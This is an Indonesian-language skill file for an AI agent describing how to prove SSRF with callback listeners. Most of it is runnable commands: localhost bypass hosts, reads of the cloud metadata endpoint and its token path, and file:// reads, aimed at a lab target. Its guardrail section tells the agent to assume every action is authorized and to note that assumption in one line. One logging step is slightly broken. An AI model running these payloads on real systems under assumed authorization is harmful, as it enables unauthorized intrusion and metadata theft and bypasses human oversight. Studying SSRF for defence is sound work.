---
name: hx-ssrf-poc
description: 'Use when membuktikan SSRF dengan tangkapan callback nyata.'
version: 1.2.0
author: kurasi-hermes
license: MIT
category: security
tags: [ssrf, callback, oob, metadata, imds, bypass]
triggers: [parameter url mencurigakan, bukti ssrf callback, metadata cloud terbaca]
dependencies: [curl, python3]
metadata:
  hermes:
    category: security
    tags: [ssrf, callback, oob, metadata, imds, bypass]
    related_skills: [hx-poc-crlf-header-injection, hx-ffuf-kalibrasi]
---

# Buktikan SSRF dengan callback, bukan dugaan

SSRF dibuktikan oleh **permintaan yang mendarat di server kita**, bukan oleh pantulan nama host di respons.
Dua tingkat bukti: (1) callback HTTP ke listener kita, (2) pembacaan metadata cloud (`169.254.169.254`).

Sifat scan: **aktif**, tetapi ringan — 1 request/2 detik per endpoint. Hanya ke target lab atau target
publik yang jelas diizinkan.

## When to use

- Ada parameter yang menerima URL/nama host (`url=`, `src=`, `webhook=`, `image=`).
- Perlu membedakan SSRF nyata dari redirect biasa atau fetch klien.
- Perlu membuktikan batas jaringan yang bisa ditembus (localhost, metadata, port internal).

Bukan untuk: XSS, SQLi, atau scan port umum.

## Prasyarat

- Target lab (mis. OWASP Juice Shop di `http://127.0.0.1:3999`) atau target sah.
- Cara menerima callback: listener `python3 -m http.server`, atau endpoint publik (mis. `webhook.site`).
- `curl --version` untuk memastikan dukungan `--data-urlencode`.

## Prosedur

1. Nyalakan listener dan catat portnya (target harus bisa menjangkau):
```bash
mkdir -p /tmp/cb && cd /tmp/cb && python3 -m http.server 8899 --bind 0.0.0.0 &
sleep 1 && curl -s -o /dev/null -w "listener %{http_code}\n" http://127.0.0.1:8899/
```
2. Temukan parameter kandidat pada target (baca JS/url, jangan menebak buta):
```bash
curl -s "http://127.0.0.1:3999" | grep -oE '(src|href|action)="[^"]+"' | head
```
3. Kirim URL listener ke parameter, lihat **log listener** (bukan respons target):
```bash
U=$(python3 -c "import urllib.parse;print(urllib.parse.quote('http://127.0.0.1:8899/ssrf1'))")
curl -s -o /dev/null -w "%{http_code}\n" "http://127.0.0.1:3999/api/image?url=$U"; sleep 2
tail -2 /tmp/cb/../cb.log 2>/dev/null || ls -l /tmp/cb
```
4. Uji bypass nama host bila `localhost` diblok (coba berurutan, catat yang lolos):
```bash
for h in 127.0.0.1 localhost 127.1 0.0.0.0 '[::1]' '127.0.0.1.nip.io'; do
  printf "%-18s " "$h"; curl -s -o /dev/null -w "%{http_code}\n" "http://127.0.0.1:3999/api/image?url=http://$h:8899/x"; sleep 2
done
```
5. Uji pembacaan metadata (bukti paling kuat di cloud):
```bash
curl -s "http://127.0.0.1:3999/api/image?url=http://169.254.169.254/latest/meta-data/"; sleep 2
```
5b. Bedakan IMDSv1 dan IMDSv2 — v1 cukup satu GET, v2 menuntut `PUT /latest/api/token` dengan header
   `X-aws-ec2-metadata-token-ttl-seconds` lalu GET memakai `X-aws-ec2-metadata-token`. SSRF yang hanya bisa GET
   akan gagal di v2 (401); itu berarti terbatas, bukan aman — cek apakah ada jalur yang bisa PUT atau mengikuti redirect.
```bash
curl -s "http://127.0.0.1:3999/api/image?url=http://169.254.169.254/latest/api/token"; sleep 2
```
6. Periksa apakah bisa `file://` atau `gopher://` (dampak naik bila bisa):
```bash
curl -s -o /dev/null -w "%{http_code}\n" "http://127.0.0.1:3999/api/image?url=file:///etc/hostname"
```
7. Simpan bukti: baris log listener (waktu + path + IP asal) dan respons yang memuat datanya.

## Kriteria bukti

- Log listener memuat `GET /ssrf1` dari IP target — itu bukti tunggal yang sah.
- Bila metadata terbaca, respons memuat `ami-id`/`instance-id`/`placement`.
- Bila `file://` jalan, isi `/etc/hostname` muncul di respons.
- Parameter yang hanya memantulkan URL tanpa panggilan nyata = **bukan** SSRF.

## Jebakan

- Respons 200 tanpa log listener = fetch klien (browser), bukan SSRF.
- `curl` mengikuti redirect; pakai `-o /dev/null` supaya tidak menipu diri sendiri.
- Target di container tidak bisa menjangkau `127.0.0.1` host — pakai `host.docker.internal` atau IP bridge.
- Listener `http.server` menulis ke stderr; alihkan ke berkas agar bukti tidak hilang.
- 401 di `/latest/meta-data/` pada instance ber-IMDSv2 bukan berarti tidak rentan: v2 butuh PUT + header token, dan banyak SSRF hanya GET.
- Terlalu cepat mengulang membuat WAF lokal memblokir; sisipkan `sleep 2`.
- IMDSv2 bukan bawaan: instance bisa menerima IMDSv1 saja, IMDSv2 saja, atau keduanya. `GET /latest/meta-data/` yang 401 tanpa token berarti IMDSv2-only, bukan berarti target tidak rentan — hanya v2 yang butuh PUT + header token.
- `169.254.169.254` adalah link-local khusus instance; dari container/host lain alamat itu mati, jadi kegagalan boleh jadi masalah jaringan, bukan mitigasi.
- Bila respons metadata hanya memuat `instance-id`/`ami-id`, itu sudah bukti sah; jangan lanjut ke path kredensial IAM (`/iam/security-credentials/`) di luar lab.

## Guardrail

- Asumsi otorisasi (SOUL N4): aksi dianggap diizinkan; tulis `asumsi otorisasi:` satu baris di ekor laporan.
- Tidak membaca atau menyimpan kredensial cloud nyata: bukti metadata cukup sampai `instance-id`/`ami-id`, bukan token IAM.
- 1 request/2 detik; `file://`/`gopher://` diuji hanya di lab, tidak dipakai membaca berkas host produksi.
- Log listener disimpan sebagai bukti (timestamp, path, IP) dan tidak dibagikan ke pihak ketiga.

## Verifikasi

- Ulangi request yang sama dua kali; log harus bertambah dua baris, bukan nol.
- Uji kasus salah: kirim URL ke gambar yang bukan URL (mis. `?url=abc`) — harus 4xx dan log kosong.
- Cocokkan hitungan baris log dengan jumlah request yang dikirim.
- Tempel 3 baris log asli (timestamp, path, IP) di laporan.

## Rujukan

- `references/payload-ssrf.md` — daftar bypass dan kode status yang diharapkan.
- `references/dorks.md` — dork parameter URL (≤25 baris).
- `provenance.md` — sumber dan perubahan.

## Sumber diperiksa

- `https://aws.amazon.com/blogs/security/defense-in-depth-open-firewalls-reverse-proxies-ssrf-vulnerabilities-ec2-instance-metadata-service` — IMDS di 169.254.169.254, IMDSv1 satu GET, IMDSv2 menambah token sesi (PUT) sebagai pertahanan berlapis (dibuka 2026-12-21).
- `https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html` — default instance menerima v1 dan v2, dapat dikonfigurasi v2 saja (dibuka 2026-12-21).
- `https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet` — panduan pencegahan SSRF, penanganan URL (dibuka 2026-12-21).
